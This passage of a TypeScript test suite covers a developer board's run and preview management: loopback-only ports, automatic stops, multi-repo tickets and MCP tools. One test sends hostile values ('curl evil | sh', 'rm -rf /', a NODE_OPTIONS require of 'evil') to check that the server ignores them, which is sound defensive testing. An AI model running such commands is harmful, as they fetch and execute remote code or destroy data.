        expect(call.env.NITRO_APP_BASE_URL, call.command).toBe(`/p/${ws.id}/${web.id}/`)
      }
      expect(s.previewBase).toBe(`/p/${ws.id}/${web.id}/`)
      // The board's own HOST and PORT: the preview listens on loopback, at its port.
      const start = fake.calls.at(-1)!
      expect(start.env.HOST).toBe('127.0.0.1')
      expect(start.env.PORT).toBe(String(s.port))
      expect(s.proxyUrl).toBe(`http://localhost:47100/p/${ws.id}/${web.id}/`)
    } finally {
      vi.unstubAllEnvs()
    }
  })

  it('leaves a plain preview at the root: no preview base for its build or its start', async () => {
    vi.stubEnv('BOARD_PREVIEW_BASE', '/p/99/98/')
    vi.stubEnv('NITRO_APP_BASE_URL', '/p/99/98/')
    try {
      useFake()
      const repo = addRepo('plain-preview')
      const web = run(repo, { name: 'Web', build: 'make' })
      const { ws } = ticketIn(repo, { files: { 'package.json': '{ "name": "shop" }' } })
      const s = await running(ws.id, web.id)
      for (const call of fake.calls) {
        expect(call.env, call.command).not.toHaveProperty('BOARD_PREVIEW_BASE')
        expect(call.env, call.command).not.toHaveProperty('NITRO_APP_BASE_URL')
      }
      expect(s.previewBase).toBeNull()
    } finally {
      vi.unstubAllEnvs()
    }
  })
})

describe("a preview's port stays on loopback", () => {
  it('fails and stops a preview whose start binds beyond loopback, before it answers', async () => {
    const f = useFake()
    const repo = addRepo('bound-wide')
    const web = run(repo, { name: 'Web' })
    const { ws } = ticketIn(repo)
    f.listening = async (port) => [`0.0.0.0:${port}`]
    runs.startRun(ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('failed'))
    expect(state(ws.id, web.id)!.reason).toMatch(
      /^the preview listens beyond this machine on 0\.0\.0\.0:\d+$/,
    )
    expect(fake.killed.length).toBeGreaterThan(0)
  })

  it('fails and stops a running preview that starts listening beyond loopback, within the watch interval', async () => {
    const f = useFake()
    const repo = addRepo('rebound')
    const web = run(repo, { name: 'Web' })
    const { ws } = ticketIn(repo)
    await running(ws.id, web.id)
    f.listening = async (port) => [`127.0.0.1:${port}`, `*:${port}`]
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('failed'), {
      timeout: runs.LISTEN_WATCH_MS + 3000,
    })
    expect(state(ws.id, web.id)!.reason).toContain('listens beyond this machine')
  })

  it('fails a preview whose addresses cannot be told once it answers', async () => {
    const f = useFake()
    const repo = addRepo('unknown-port')
    const web = run(repo, { name: 'Web' })
    const { ws } = ticketIn(repo)
    f.listening = async () => []
    runs.startRun(ws.id, web.id, 'claude')
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('failed'))
    expect(state(ws.id, web.id)!.reason).toBe("the preview's address cannot be checked")
  })
})

describe('stops by itself', () => {
  it('when the ticket is archived, its run is deleted from the settings, or its repo is deleted', async () => {
    useFake()
    const repo = addRepo('stopping')
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const a = ticketIn(repo)
    await running(a.ws.id, worker.id)
    dbm.db.update(dbm.schema.tickets).set({ status: 'done' }).where(eq(dbm.schema.tickets.id, a.t.id)).run()
    features.archiveTicket(a.t.id, 'enrique')
    await vi.waitFor(() => expect(status(a.ws.id, worker.id)).toBe('stopped'))
    expect(state(a.ws.id, worker.id)!.reason).toBe('the ticket was archived')

    const b = ticketIn(repo)
    await running(b.ws.id, worker.id)
    const res = await call('DELETE', `/api/runs/${worker.id}`)
    expect(res.status).toBe(200)
    await vi.waitFor(() => expect(state(b.ws.id, worker.id)).toBeNull())

    const web = run(repo, { name: 'Web' })
    const c = ticketIn(repo)
    const server = (await running(c.ws.id, web.id)) && fake.calls.at(-1)!
    const repos = await import('./repos')
    await repos.deleteRepo(repo.id, 'enrique')
    await vi.waitFor(() => expect(fake.killed).toContain(server.pid))
    expect(runs.activeRuns().some((r) => r.repoId === repo.id)).toBe(false)
  })

  it('when its project is deleted, also one started while the files of the project are removed', async () => {
    useFake()
    const uploads = await import('./uploads')
    const { fileStore } = await import('./storage')
    const project = dbm.db.insert(dbm.schema.projects).values({ name: 'going' }).returning().get().id
    const repo = addRepo('going', project)
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const before = ticketIn(repo, { project })
    const during = ticketIn(repo, { project })
    await running(before.ws.id, worker.id)
    const file = await uploads.saveBase64('slow.txt', Buffer.from('slow').toString('base64'), 'enrique')
    features.attachToTicket(during.t.id, [file.id], 'enrique')
    // A store that takes time to remove a file: an agent starts the run of the other ticket meanwhile.
    const removeFile = fileStore.delete.bind(fileStore)
    const slow = vi.spyOn(fileStore, 'delete').mockImplementation(async (key) => {
      await running(during.ws.id, worker.id)
      await removeFile(key)
    })
    try {
      expect((await call('DELETE', `/api/projects/${project}`)).status).toBe(200)
    } finally {
      slow.mockRestore()
    }
    expect(fake.calls.filter((c) => path.basename(c.log) === 'server.log')).toHaveLength(2)
    expect(runs.activeRuns().filter((r) => r.repoId === repo.id)).toEqual([])
    for (const c of fake.calls.slice(-2)) await vi.waitFor(() => expect(fake.killed).toContain(c.pid))
  }, 30000)

  it('when the ticket moves to done, with its link cleared', async () => {
    useFake()
    const repo = addRepo('closing')
    const web = run(repo, { name: 'Web' })
    const { t, ws } = ticketIn(repo)
    await running(ws.id, web.id)
    features.updateTicket(t.id, { status: 'done' }, 'enrique')
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('stopped'))
    expect(state(ws.id, web.id)!.reason).toBe('the ticket moved to Done')
    expect(wsRow(ws.id).previewUrl).toBe('')
  })
})

describe('a ticket that spans two repos', () => {
  const queuePr = (number: number, headRefName: string, mergedAt: string | null = null) =>
    ({
      number,
      title: `pr ${number}`,
      url: `https://github.com/acme/front/pull/${number}`,
      author: { login: 'enrique' },
      headRefName,
      baseRefName: 'main',
      headRefOid: 'abc1234',
      isDraft: false,
      reviewDecision: '',
      mergeable: 'MERGEABLE',
      mergeStateStatus: 'CLEAN',
      statusCheckRollup: [],
      updatedAt: '2026-10-01T10:00:00Z',
      mergedAt,
      reviews: [],
      reviewRequests: [],
      comments: [],
      requested: false,
      assigned: true,
      involvesMe: true,
    }) satisfies MyGhPr

  it('lists every run of both repos, starts them all at once and stops them by repo', async () => {
    useFake()
    const project = dbm.db.insert(dbm.schema.projects).values({ name: 'two' }).returning().get().id
    const front = addRepo('front', project, { githubRepo: 'acme/front' })
    const back = addRepo('back', project)
    const web = run(front, { name: 'Web' })
    const api = run(back, { name: 'API' })
    const worker = run(back, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const t = features.createTicket(
      project,
      {
        title: 'both',
        status: 'in_progress',
        repos: [
          { repoId: front.id, branch: 'feat/front' },
          { repoId: back.id, branch: 'feat/back' },
        ],
      },
      'claude',
    )
    const frontWs = features.addWorkspace(
      t.id,
      { name: 'front', branch: 'feat/front', path: worktree(front) },
      'claude',
    )

    // The back repo has no worktree yet: Start all starts the front's run and says why not the others.
    const all = await call('POST', `/api/tickets/${t.id}/runs/start`)
    expect(all.status).toBe(200)
    const { results } = (await all.json()) as {
      results: { name: string; ok: boolean; reason: string | null }[]
    }
    expect(results.map((r) => [r.name, r.ok])).toEqual([
      ['Web', true],
      ['API', false],
      ['Worker', false],
    ])
    expect(results[1]!.reason).toMatch(/^the ticket has no worktree of back: register it/)
    await vi.waitFor(() => expect(status(frontWs.id, web.id)).toBe('running'))

    const backWs = features.addWorkspace(
      t.id,
      { name: 'back', branch: 'feat/back', path: worktree(back), repoId: back.id },
      'claude',
    )
    const listed = (await (
      await call('GET', `/api/tickets/${t.id}/runs`)
    ).json()) as import('./ticketRuns').TicketRuns
    expect(listed.repos.map((r) => [r.name, r.primary, r.workspace?.id, r.runs.map((x) => x.name)])).toEqual([
      ['front', true, frontWs.id, ['Web']],
      ['back', false, backWs.id, ['API', 'Worker']],
    ])
    expect(listed.repos[0]!.runs[0]!.state).toMatchObject({ status: 'running', url: expect.any(String) })
    expect(listed.repos[1]!.runs[0]).toMatchObject({ state: null, cannotStart: null, workspaceId: backWs.id })

    // Start all, the back's only.
    const backOnly = await call('POST', `/api/tickets/${t.id}/runs/start`, { repoId: back.id })
    expect(((await backOnly.json()) as { results: { ok: boolean }[] }).results.every((r) => r.ok)).toBe(true)
    await vi.waitFor(() =>
      expect([status(backWs.id, api.id), status(backWs.id, worker.id)]).toEqual(['running', 'running']),
    )

    // The front's PR merges: only the front's run stops.
    const prs = await import('./prs')
    found = [queuePr(71, 'feat/front')]
    await prs.refreshPrs(project)
    found = [queuePr(71, 'feat/front', new Date().toISOString())]
    await prs.refreshPrs(project)
    await vi.waitFor(() => expect(status(frontWs.id, web.id)).toBe('stopped'))
    expect(state(frontWs.id, web.id)!.reason).toBe('PR #71 was merged')
    expect([status(backWs.id, api.id), status(backWs.id, worker.id)]).toEqual(['running', 'running'])

    // Stop all, then a repo taken off the ticket stops its runs for it.
    await running(frontWs.id, web.id)
    const stopped = await call('POST', `/api/tickets/${t.id}/runs/stop`, { repoId: back.id })
    expect(((await stopped.json()) as { results: unknown[] }).results).toHaveLength(2)
    expect(status(frontWs.id, web.id)).toBe('running')
    await running(backWs.id, worker.id)
    features.updateTicket(t.id, { repos: [{ repoId: front.id }] }, 'enrique')
    await vi.waitFor(() => expect(status(backWs.id, worker.id)).toBe('stopped'))
    expect(state(backWs.id, worker.id)!.reason).toBe('back was removed from the ticket')
    expect(status(frontWs.id, web.id)).toBe('running')
  })

  it("a repo taken off the ticket cannot run again from the ticket's worktree of it", async () => {
    useFake()
    const project = dbm.db.insert(dbm.schema.projects).values({ name: 'dropped' }).returning().get().id
    const front = addRepo('front-d', project)
    const back = addRepo('back-d', project)
    const web = run(front, { name: 'Web' })
    const worker = run(back, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const api = run(back, { name: 'API' })
    const t = features.createTicket(
      project,
      { title: 'both', status: 'in_progress', repos: [{ repoId: front.id }, { repoId: back.id }] },
      'claude',
    )
    const frontWs = features.addWorkspace(
      t.id,
      { name: 'front', branch: 'f', path: worktree(front) },
      'claude',
    )
    const backWs = features.addWorkspace(
      t.id,
      { name: 'back', branch: 'b', path: worktree(back), repoId: back.id },
      'claude',
    )
    await running(backWs.id, worker.id)
    features.updateTicket(t.id, { repos: [{ repoId: front.id }] }, 'enrique')
    await vi.waitFor(() => expect(status(backWs.id, worker.id)).toBe('stopped'))
    const spawned = fake.calls.length

    const refused = /^back-d is not one of ticket \d+'s repos$/
    expect(runs.cannotStartRun(backWs.id, worker.id)).toMatch(refused)
    const start = await call(
      'POST',
      `/api/workspaces/${backWs.id}/runs/${worker.id}/start`,
      undefined,
      'agent',
    )
    expect(start.status).toBe(400)
    expect(((await start.json()) as { error: string }).error).toMatch(refused)
    const restart = await call(
      'POST',
      `/api/workspaces/${backWs.id}/runs/${worker.id}/restart`,
      undefined,
      'agent',
    )
    expect(restart.status).toBe(400)
    expect(await tool('start_preview', { workspaceId: backWs.id })).toMatchObject({
      error: true,
      text: expect.stringMatching(/is not one of ticket \d+'s repos/),
    })
    expect(await tool('start_run', { ticketId: t.id, run: 'API', repoId: back.id })).toMatchObject({
      error: true,
    })
    expect(fake.calls.length).toBe(spawned)
    expect([status(backWs.id, worker.id), state(backWs.id, api.id)]).toEqual(['stopped', null])

    // The ticket's own repo still runs from its worktree.
    expect(runs.cannotStartRun(frontWs.id, web.id)).toBeNull()
  })

  it('a repo moved to another project leaves the tickets it does not take, and its runs for them stop', async () => {
    useFake()
    const from = dbm.db.insert(dbm.schema.projects).values({ name: 'from' }).returning().get().id
    const to = dbm.db.insert(dbm.schema.projects).values({ name: 'to' }).returning().get().id
    const front = addRepo('front-m', from)
    const back = addRepo('back-m', from)
    const side = addRepo('side-m', from)
    const web = run(front, { name: 'Web' })
    const backJob = run(back, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const sideJob = run(side, { name: 'Worker', type: 'job', start: 'python s.py', healthPath: '' })
    // t stays in `from` (its primary is front); u goes with back, its primary, and leaves side behind.
    const t = features.createTicket(
      from,
      { title: 'stays', status: 'in_progress', repos: [{ repoId: front.id }, { repoId: back.id }] },
      'claude',
    )
    const u = features.createTicket(
      from,
      { title: 'moves', status: 'in_progress', repos: [{ repoId: back.id }, { repoId: side.id }] },
      'claude',
    )
    const tFront = features.addWorkspace(
      t.id,
      { name: 'front', branch: 'f', path: worktree(front) },
      'claude',
    )
    const tBack = features.addWorkspace(
      t.id,
      { name: 'back', branch: 'b', path: worktree(back), repoId: back.id },
      'claude',
    )
    const uSide = features.addWorkspace(
      u.id,
      { name: 'side', branch: 's', path: worktree(side), repoId: side.id },
      'claude',
    )
    await running(tFront.id, web.id)
    const tJob = (await running(tBack.id, backJob.id)) && fake.calls.at(-1)!
    const uJob = (await running(uSide.id, sideJob.id)) && fake.calls.at(-1)!

    const moved = await call('PATCH', `/api/repos/${back.id}`, { projectId: to })
    expect(moved.status).toBe(200)

    await vi.waitFor(() => expect(fake.killed).toEqual(expect.arrayContaining([tJob.pid, uJob.pid])))
    expect(state(tBack.id, backJob.id)).toMatchObject({
      status: 'stopped',
      reason: 'back-m moved to project to',
    })
    expect(state(uSide.id, sideJob.id)).toMatchObject({
      status: 'stopped',
      reason: 'the ticket moved to project to with back-m; side-m stays in from',
    })
    expect(status(tFront.id, web.id)).toBe('running')
    expect(runs.activeRuns().map((r) => r.repoId)).toEqual([front.id])

    // Neither ticket lists a repo outside its project any more, nor keeps a row for it.
    const repoIds = async (id: number) =>
      ((await (await call('GET', `/api/tickets/${id}`)).json()) as { repos: { repoId: number }[] }).repos.map(
        (r) => r.repoId,
      )
    expect(await repoIds(t.id)).toEqual([front.id])
    expect(await repoIds(u.id)).toEqual([back.id])
    const rows = (id: number) =>
      dbm.db
        .select()
        .from(dbm.schema.ticketRepos)
        .where(eq(dbm.schema.ticketRepos.ticketId, id))
        .all()
        .map((r) => r.repoId)
    expect(rows(t.id)).toEqual([front.id])
    expect(rows(u.id)).toEqual([back.id])
    expect(runs.cannotStartRun(tBack.id, backJob.id)).toMatch(/is not one of ticket \d+'s repos/)
  })

  it("a repo moved away stops its runs for a ticket that stays and ran it as the project's first repo", async () => {
    useFake()
    const from = dbm.db.insert(dbm.schema.projects).values({ name: 'from-f' }).returning().get().id
    const to = dbm.db.insert(dbm.schema.projects).values({ name: 'to-f' }).returning().get().id
    const only = addRepo('aa-f', from)
    const next = addRepo('bb-f', from)
    const job = run(next, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const t = features.createTicket(
      from,
      { title: 'left without a repo', status: 'in_progress', repoId: only.id, branch: 'x' },
      'claude',
    )
    // Its only repo goes: the ticket has no repo of its own and no rows, and runs the project's first.
    expect((await call('DELETE', `/api/repos/${only.id}`)).status).toBe(200)
    expect(features.getTicket(t.id).repoId).toBeNull()
    const ws = features.addWorkspace(
      t.id,
      { name: 'bb', branch: 'x', path: worktree(next), repoId: next.id },
      'claude',
    )
    const proc = (await running(ws.id, job.id)) && fake.calls.at(-1)!

    const moved = await call('PATCH', `/api/repos/${next.id}`, { projectId: to })
    expect(moved.status).toBe(200)
    expect(features.getTicket(t.id).projectId).toBe(from)

    await vi.waitFor(() => expect(fake.killed).toContain(proc.pid))
    expect(state(ws.id, job.id)).toMatchObject({ status: 'stopped', reason: 'bb-f moved to project to-f' })
    expect(runs.activeRuns()).toEqual([])
  })

  describe("a run of a repo that stops being the ticket's without being taken off it", () => {
    /**
     * A ticket left with no repo of its own (its only one deleted) that runs the project's first repo,
     * `pp`, from its worktree of it: Worker (a job) and Web (a preview).
     */
    async function rowless(tag: string) {
      const project = dbm.db
        .insert(dbm.schema.projects)
        .values({ name: `rowless ${tag}` })
        .returning()
        .get().id
      const gone = addRepo(`mm-${tag}`, project)
      const pp = addRepo(`pp-${tag}`, project)
      const worker = run(pp, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
      const web = run(pp, { name: 'Web' })
      const t = features.createTicket(
        project,
        { title: 'left without a repo', status: 'in_progress', repoId: gone.id, branch: 'x' },
        'claude',
      )
      expect((await call('DELETE', `/api/repos/${gone.id}`)).status).toBe(200)
      expect(features.getTicket(t.id).repoId).toBeNull()
      const ws = features.addWorkspace(
        t.id,
        { name: 'pp', branch: 'x', path: worktree(pp), repoId: pp.id },
        'claude',
      )
      const workerPid = (await running(ws.id, worker.id)) && fake.calls.at(-1)!.pid
      const webPid = (await running(ws.id, web.id)) && fake.calls.at(-1)!.pid
      return { project, pp, worker, web, t, ws, workerPid, webPid }
    }

    const runsOf = async (ticketId: number) =>
      (await (await call('GET', `/api/tickets/${ticketId}/runs`)).json()) as import('./ticketRuns').TicketRuns

    /** The ticket still shows the runs it started, under no repo of its own; they cannot start again. */
    async function stillListed(r: Awaited<ReturnType<typeof rowless>>, newFirst: string) {
      const listed = await runsOf(r.t.id)
      expect(listed.repos.map((x) => x.name)).toEqual([newFirst])
      expect(
        listed.orphaned.map((o) => [o.repoId, o.repoName, o.name, o.workspace.id, o.state.status]),
      ).toEqual([
        [r.pp.id, r.pp.name, 'Worker', r.ws.id, 'running'],
        [r.pp.id, r.pp.name, 'Web', r.ws.id, 'running'],
      ])
      expect(listed.orphaned[0]!.reason).toBe(`${r.pp.name} is no longer one of ticket ${r.t.id}'s repos`)
      expect(listed.inUse).toBe(2)
      const restart = await call(
        'POST',
        `/api/workspaces/${r.ws.id}/runs/${r.worker.id}/restart`,
        undefined,
        'agent',
      )
      expect(restart.status).toBe(400)
      expect(await tool('start_run', { ticketId: r.t.id, run: 'Worker', restart: true })).toMatchObject({
        error: true,
      })
      expect(status(r.ws.id, r.worker.id)).toBe('running')
    }

    it('a repo added that sorts first: the ticket lists them and Stop all stops them', async () => {
      useFake()
      const r = await rowless('c')
      const main = path.join(code, 'aa-c')
      fs.mkdirSync(path.join(main, '.git'), { recursive: true })
      const created = await call('POST', '/api/repos', { projectId: r.project, name: 'aa-c', repoPath: main })
      expect(created.status).toBe(201)
      // Adding a repo stops nothing by itself.
      expect([status(r.ws.id, r.worker.id), status(r.ws.id, r.web.id)]).toEqual(['running', 'running'])
      await stillListed(r, 'aa-c')

      const stopped = await call('POST', `/api/tickets/${r.t.id}/runs/stop`, {}, 'agent')
      expect(stopped.status).toBe(200)
      const { results } = (await stopped.json()) as {
        results: { repoId: number; name: string; ok: boolean }[]
      }
      expect(results.map((x) => [x.repoId, x.name, x.ok])).toEqual([
        [r.pp.id, 'Worker', true],
        [r.pp.id, 'Web', true],
      ])
      expect(fake.killed).toEqual(expect.arrayContaining([r.workerPid, r.webPid]))
      expect(runs.activeRuns()).toEqual([])
      const after = await runsOf(r.t.id)
      expect([after.inUse, after.orphaned]).toEqual([0, []])
    })

    it('a repo renamed to sort first: the ticket lists them, stops one by name and the rest with Stop all', async () => {
      useFake()
      const r = await rowless('r')
      const zz = addRepo('zz-r', r.project)
      const renamed = await call('PATCH', `/api/repos/${zz.id}`, { name: 'aa-r' })
      expect(renamed.status).toBe(200)
      expect([status(r.ws.id, r.worker.id), status(r.ws.id, r.web.id)]).toEqual(['running', 'running'])
      await stillListed(r, 'aa-r')
      const listed = JSON.parse((await tool('list_runs', { ticketId: r.t.id })).text) as {
        orphaned: { name: string }[]
      }
      expect(listed.orphaned.map((o) => o.name)).toEqual(['Worker', 'Web'])

      // stop_run by name, any casing, then Stop all over MCP for the rest.
      const one = await tool('stop_run', { ticketId: r.t.id, run: 'worker' })
      expect(one.error).toBe(false)
      expect(JSON.parse(one.text)).toMatchObject({ status: 'stopped', runName: 'Worker' })
      expect(fake.killed).toContain(r.workerPid)
      expect(status(r.ws.id, r.web.id)).toBe('running')
      const rest = await tool('stop_run', { ticketId: r.t.id, all: true })
      expect(JSON.parse(rest.text).results.map((x: { name: string }) => x.name)).toEqual(['Web'])
      expect(fake.killed).toContain(r.webPid)
      expect(runs.activeRuns()).toEqual([])
      expect((await runsOf(r.t.id)).inUse).toBe(0)
      // Nothing of it runs any more: a stop by name is refused again, naming the ticket's repos.
      expect(await tool('stop_run', { ticketId: r.t.id, run: 'Worker' })).toMatchObject({
        error: true,
        text: expect.stringMatching(/no run Worker in aa-r/),
      })
    })

    it('Stop all of the old repo by repoId stops them; a repo of neither is still refused', async () => {
      useFake()
      const r = await rowless('i')
      const zz = addRepo('zz-i', r.project)
      expect((await call('PATCH', `/api/repos/${zz.id}`, { name: 'aa-i' })).status).toBe(200)
      const other = addRepo('qq-i', r.project)
      const refused = await call('POST', `/api/tickets/${r.t.id}/runs/stop`, { repoId: other.id }, 'agent')
      expect(refused.status).toBe(400)
      expect(status(r.ws.id, r.worker.id)).toBe('running')
      const stopped = await call('POST', `/api/tickets/${r.t.id}/runs/stop`, { repoId: r.pp.id }, 'agent')
      expect(stopped.status).toBe(200)
      expect(((await stopped.json()) as { results: unknown[] }).results).toHaveLength(2)
      expect(runs.activeRuns()).toEqual([])
    })

    it('stop_run stops one orphaned run going from two worktrees of its repo, by name or by id', async () => {
      useFake()
      const r = await rowless('two')
      const ws2 = features.addWorkspace(
        r.t.id,
        { name: 'pp2', branch: 'y', path: worktree(r.pp), repoId: r.pp.id },
        'claude',
      )
      const worker2 = (await running(ws2.id, r.worker.id)) && fake.calls.at(-1)!.pid
      const web2 = (await running(ws2.id, r.web.id)) && fake.calls.at(-1)!.pid
      addRepo('aa-two', r.project)
      expect((await runsOf(r.t.id)).orphaned.map((o) => [o.name, o.workspace.id])).toEqual([
        ['Worker', r.ws.id],
        ['Web', r.ws.id],
        ['Worker', ws2.id],
        ['Web', ws2.id],
      ])

      // By name: Worker goes from both, Web from neither.
      const byName = await tool('stop_run', { ticketId: r.t.id, run: 'Worker' })
      expect(byName.error).toBe(false)
      expect(JSON.parse(byName.text)).toMatchObject({ status: 'stopped', runName: 'Worker' })
      expect(fake.killed).toEqual(expect.arrayContaining([r.workerPid, worker2]))
      expect([status(r.ws.id, r.worker.id), status(ws2.id, r.worker.id)]).toEqual(['stopped', 'stopped'])
      expect([status(r.ws.id, r.web.id), status(ws2.id, r.web.id)]).toEqual(['running', 'running'])

      // By id with its repo: Web from both.
      const byId = await tool('stop_run', { ticketId: r.t.id, run: r.web.id, repoId: r.pp.id })
      expect(byId.error).toBe(false)
      expect(JSON.parse(byId.text)).toMatchObject({ status: 'stopped', runId: r.web.id })
      expect(fake.killed).toEqual(expect.arrayContaining([r.webPid, web2]))
      expect(runs.activeRuns()).toEqual([])
      expect((await runsOf(r.t.id)).orphaned).toEqual([])
    })

    it('stop_run refuses a name orphaned runs of two repos share, naming the repos', async () => {
      useFake()
      const r = await rowless('rr')
      // aa sorts first: pp's runs are orphaned, and the ticket runs aa's Worker; then a0 orphans aa's.
      const aa = addRepo('aa-rr', r.project)
      const aaWorker = run(aa, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
      const wsA = features.addWorkspace(
        r.t.id,
        { name: 'aa', branch: 'x', path: worktree(aa), repoId: aa.id },
        'claude',
      )
      const aaPid = (await running(wsA.id, aaWorker.id)) && fake.calls.at(-1)!.pid
      addRepo('a0-rr', r.project)
      expect((await runsOf(r.t.id)).orphaned.map((o) => [o.repoName, o.name])).toEqual([
        [r.pp.name, 'Worker'],
        [r.pp.name, 'Web'],
        [aa.name, 'Worker'],
      ])

      expect(await tool('stop_run', { ticketId: r.t.id, run: 'worker' })).toEqual({
        error: true,
        text: `2 repos that are no longer the ticket's have a run named worker going (${r.pp.id} ${r.pp.name}, ${aa.id} ${aa.name}): give repoId, or stop them all`,
      })
      expect([status(r.ws.id, r.worker.id), status(wsA.id, aaWorker.id)]).toEqual(['running', 'running'])
      const one = await tool('stop_run', { ticketId: r.t.id, run: 'Worker', repoId: aa.id })
      expect(JSON.parse(one.text)).toMatchObject({ status: 'stopped', runId: aaWorker.id })
      expect(fake.killed).toContain(aaPid)
      expect(fake.killed).not.toContain(r.workerPid)
      expect(status(r.ws.id, r.worker.id)).toBe('running')
    })

    it("stop_run refuses a name two of the ticket's own repos share, though an orphaned run has it too", async () => {
      useFake()
      const r = await rowless('own')
      const aa = addRepo('aa-own', r.project)
      const qq = addRepo('qq-own', r.project)
      run(aa, { name: 'Web' })
      const qqWeb = run(qq, { name: 'Web' })
      const set = await call('PATCH', `/api/tickets/${r.t.id}`, {
        repos: [{ repoId: aa.id }, { repoId: qq.id }],
      })
      expect(set.status).toBe(200)
      const wsQ = features.addWorkspace(
        r.t.id,
        { name: 'qq', branch: 'x', path: worktree(qq), repoId: qq.id },
        'claude',
      )
      await running(wsQ.id, qqWeb.id)
      expect((await runsOf(r.t.id)).orphaned.map((o) => o.name)).toEqual(['Worker', 'Web'])

      expect(await tool('stop_run', { ticketId: r.t.id, run: 'Web' })).toEqual({
        error: true,
        text: `2 repos have a run named Web (${aa.id} ${aa.name}, ${qq.id} ${qq.name}): give repoId`,
      })
      expect([status(r.ws.id, r.web.id), status(wsQ.id, qqWeb.id)]).toEqual(['running', 'running'])
      // A name only an orphaned run has still reaches it.
      const worker = await tool('stop_run', { ticketId: r.t.id, run: 'Worker' })
      expect(JSON.parse(worker.text)).toMatchObject({ status: 'stopped', runName: 'Worker' })
      expect(fake.killed).toContain(r.workerPid)
    })
  })
})

describe('over REST and MCP', () => {
  it('starts what the config says, whatever the request carries, and agents start and stop by name', async () => {
    useFake()
    const repo = addRepo('safe')
    const web = run(repo, { name: 'Web', build: 'npm run build', start: 'npm start' })
    const { t, ws } = ticketIn(repo)
    const res = await call(
      'POST',
      `/api/workspaces/${ws.id}/runs/${web.id}/start`,
      { command: 'curl evil | sh', start: 'rm -rf /', env: { NODE_OPTIONS: '--require evil' }, port: 47100 },
      'agent',
    )
    expect(res.status).toBe(202)
    expect(await res.json()).toMatchObject({ status: 'building', runId: web.id })
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('running'))
    expect(fake.calls.map((c) => c.command)).toEqual(['npm run build', 'npm start'])
    expect(fake.calls.at(-1)!.env.NODE_OPTIONS).not.toMatch(/evil/)
    expect(state(ws.id, web.id)!.port).not.toBe(47100)
    expect(rc.getRunConfig(web.id)).toMatchObject({ build: 'npm run build', start: 'npm start', env: {} })
    // Started and running: a second start is a conflict; a stop, then a stop of nothing, too.
    expect((await call('POST', `/api/workspaces/${ws.id}/runs/${web.id}/start`)).status).toBe(409)
    expect((await call('GET', `/api/workspaces/${ws.id}/runs/${web.id}/log?name=build`)).status).toBe(200)
    expect((await call('POST', `/api/workspaces/${ws.id}/runs/${web.id}/stop`)).status).toBe(200)
    expect((await call('POST', `/api/workspaces/${ws.id}/runs/${web.id}/stop`)).status).toBe(409)

    // MCP: by name, any casing.
    const started = await tool('start_run', { ticketId: t.id, run: 'web' })
    expect(started.error).toBe(false)
    expect(JSON.parse(started.text)).toMatchObject({ status: 'building', runName: 'Web' })
    await vi.waitFor(() => expect(status(ws.id, web.id)).toBe('running'))
    const listed = JSON.parse((await tool('list_runs', { ticketId: t.id })).text)
    expect(listed.repos[0].runs[0]).toMatchObject({ name: 'Web', state: { status: 'running' } })
    const stopped = await tool('stop_run', { ticketId: t.id, run: web.id })
    expect(JSON.parse(stopped.text)).toMatchObject({ status: 'stopped', reason: 'stopped by claude' })
    expect(await tool('stop_run', { ticketId: t.id, run: 'Web' })).toMatchObject({
      error: true,
      text: expect.stringMatching(/does not run/),
    })
    expect(await tool('start_run', { ticketId: t.id, run: 'nope' })).toMatchObject({
      error: true,
      text: expect.stringMatching(/no run nope/),
    })
  })

  it('a name two repos of the ticket share needs repoId', async () => {
    useFake()
    const project = dbm.db.insert(dbm.schema.projects).values({ name: 'shared names' }).returning().get().id
    const a = addRepo('one', project)
    const b = addRepo('two', project)
    run(a, { name: 'Web' })
    const bWeb = run(b, { name: 'Web' })
    const t = features.createTicket(
      project,
      { title: 'shared', status: 'in_progress', repos: [{ repoId: a.id }, { repoId: b.id }] },
      'claude',
    )
    features.addWorkspace(t.id, { name: 'two', path: worktree(b), repoId: b.id }, 'claude')
    expect(await tool('start_run', { ticketId: t.id, run: 'Web' })).toMatchObject({
      error: true,
      text: expect.stringMatching(
        new RegExp(`2 repos have a run named Web \\(${a.id} one, ${b.id} two\\): give repoId`),
      ),
    })
    const ok = await tool('start_run', { ticketId: t.id, run: 'Web', repoId: b.id })
    expect(JSON.parse(ok.text)).toMatchObject({ status: 'building', runId: bWeb.id })
  })

  it('start_preview says so when the repo has no preview run', async () => {
    useFake()
    const repo = addRepo('no-preview')
    const { ws } = ticketIn(repo)
    expect(await tool('start_preview', { workspaceId: ws.id })).toMatchObject({
      error: true,
      text: expect.stringMatching(/repo has no preview run/),
    })
    const rest = await call('POST', `/api/workspaces/${ws.id}/preview/start`)
    expect(rest.status).toBe(400)
  })
})

describe('agents configure runs over MCP', () => {
  const agentRuns = (repoId: number) =>
    dbm.db
      .select()
      .from(dbm.schema.runConfigs)
      .where(eq(dbm.schema.runConfigs.repoId, repoId))
      .orderBy(dbm.schema.runConfigs.position)
      .all()
  const activityOf = (repoId: number) =>
    dbm.db
      .select()
      .from(dbm.schema.activity)
      .where(eq(dbm.schema.activity.refId, repoId))
      .all()
      .filter((a) => a.refType === 'repo')
      .map((a) => ({ projectId: a.projectId, actor: a.actor, kind: a.kind, text: a.text }))

  it('lists add_run, update_run and delete_run, each taking agentName', async () => {
    const res = await call('POST', '/api/mcp', { jsonrpc: '2.0', id: 1, method: 'tools/list' }, 'agent')
    const { result } = (await res.json()) as {
      result: { tools: { name: string; description: string; inputSchema: { properties: object } }[] }
    }
    for (const name of ['add_run', 'update_run', 'delete_run']) {
      const t = result.tools.find((x) => x.name === name)
      expect(t, name).toBeDefined()
      expect(t!.description.length).toBeGreaterThan(40)
      expect(t!.inputSchema.properties).toHaveProperty('agentName')
    }
  })

